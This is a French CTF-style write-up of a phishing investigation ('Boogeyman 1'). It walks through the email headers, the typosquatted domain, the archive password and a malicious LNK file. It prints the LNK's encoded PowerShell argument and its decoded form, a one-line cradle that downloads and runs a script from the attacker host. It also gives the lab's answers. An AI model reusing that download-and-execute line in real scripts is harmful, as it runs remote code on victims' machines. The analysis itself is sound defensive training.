# Boogeyman 1 — 1. Analyse de l'e-mail de phishing

**Julianne**, employée du service financier de **Quick Logistics LLC**, reçoit une relance concernant une **facture impayée** de la part de son partenaire **B Packaging Inc.** La pièce jointe est malveillante et compromet son poste. L'équipe sécurité a repéré son exécution, et d'autres employés de la finance ont signalé des e-mails similaires : il s'agit d'une **attaque ciblée** contre l'équipe finance. La technique initiale est attribuée à un nouveau groupe, **Boogeyman**, connu pour viser le secteur de la logistique.

**Mission** : analyser la compromission et en évaluer l'impact.

| Artefact | Contenu |
|:--|:--|
| `dump.eml` | L'e-mail de phishing |
| `powershell.json` | Les logs PowerShell du poste (partie 2) |
| `capture.pcapng` | La capture réseau (partie 3) |

---

## 1. Guide d'investigation

Deux façons d'analyser l'e-mail et d'en extraire la pièce jointe :

| Méthode | Principe |
|:--|:--|
| **Manuelle** | Lire le fichier avec `cat`, `grep`, `sed`, puis décoder la pièce jointe (Base64 en bas du fichier) |
| **Simple** | Double-cliquer sur le `.eml` pour l'ouvrir dans **Thunderbird** et enregistrer la pièce jointe |

```bash
# Reconstruire la pièce jointe à partir de sa partie Base64 (copiée dans un fichier, sans retours à la ligne)
cat payload.b64 | base64 -d > Invoice.zip

# Analyser le raccourci extrait de l'archive
lnkparse Invoice_20230103.lnk
```

---

## 2. Questions

### Question 1 — Quelle adresse a envoyé l'e-mail ?

**Méthode** : ouvrir l'e-mail dans Thunderbird.

![L'e-mail de phishing dans Thunderbird](00-Images/mail.png)

**Réponse** : `agriffin@bpakcaging.xyz`

> [!NOTE]
> `bpakcaging.xyz` imite **B Packaging** : c'est du **typosquatting** (lettres inversées).

### Question 2 — Quelle est l'adresse de la victime ?

**Réponse** : `julianne.westcott@hotmail.com`

### Question 3 — Quel service de relais d'e-mails l'attaquant a-t-il utilisé ? (d'après les en-têtes `DKIM` et `List-Unsubscribe`)

![En-têtes DKIM et List-Unsubscribe](00-Images/elastice.png)

**Réponse** : `elasticemail`

### Question 4 — Quel fichier contient la pièce jointe chiffrée ?

![Le fichier LNK dans l'archive](00-Images/lnk.png)

**Réponse** : `Invoice_20230103.lnk`

### Question 5 — Quel est le mot de passe de l'archive ?

**Méthode** : il est écrit **dans le corps de l'e-mail**, une technique classique pour que l'archive chiffrée échappe à l'analyse antivirus.

**Réponse** : `Invoice2023!`

### Question 6 — Quel payload encodé contient le champ « Command Line Arguments » ?

**Méthode** : `lnkparse Invoice_20230103.lnk`.

![Sortie de lnkparse](00-Images/lnkbase64.png)

**Réponse** :

```text
aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0ACkALgBkAG8AdwBuAGwAbwBhAGQAcwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZgBpAGwAZQBzAC4AYgBwAGEAawBjAGEAZwBpAG4AZwAuAHgAeQB6AC8AdQBwAGQAYQB0AGUAJwApAA
```

> [!NOTE]
> C'est du Base64 encodé en **UTF-16LE**, le format attendu par l'option `-EncodedCommand` de PowerShell. Dans CyberChef : *From Base64*, puis *Decode text (UTF-16LE)*.

![Payload décodé](00-Images/decode.png)

Une fois décodé :

```powershell
iex (new-object net.webclient).downloadstring('http://files.bpakcaging.xyz/update')
```

| Élément | Rôle |
|:--|:--|
| `downloadstring('http://files.bpakcaging.xyz/update')` | Télécharge le script suivant **en mémoire** |
| `iex` | L'**exécute** immédiatement : rien n'est écrit sur le disque |

---

> [!TIP]
> **À retenir**
> - Domaine **typosquatté** (`bpakcaging.xyz`) et relais légitime (**Elastic Email**) pour paraître crédible.
> - Archive **chiffrée** dont le mot de passe est dans l'e-mail : elle échappe à l'antivirus.
> - Le **LNK** lance un PowerShell **`-EncodedCommand`** (Base64 UTF-16LE) qui télécharge et exécute le stage suivant **en mémoire**.
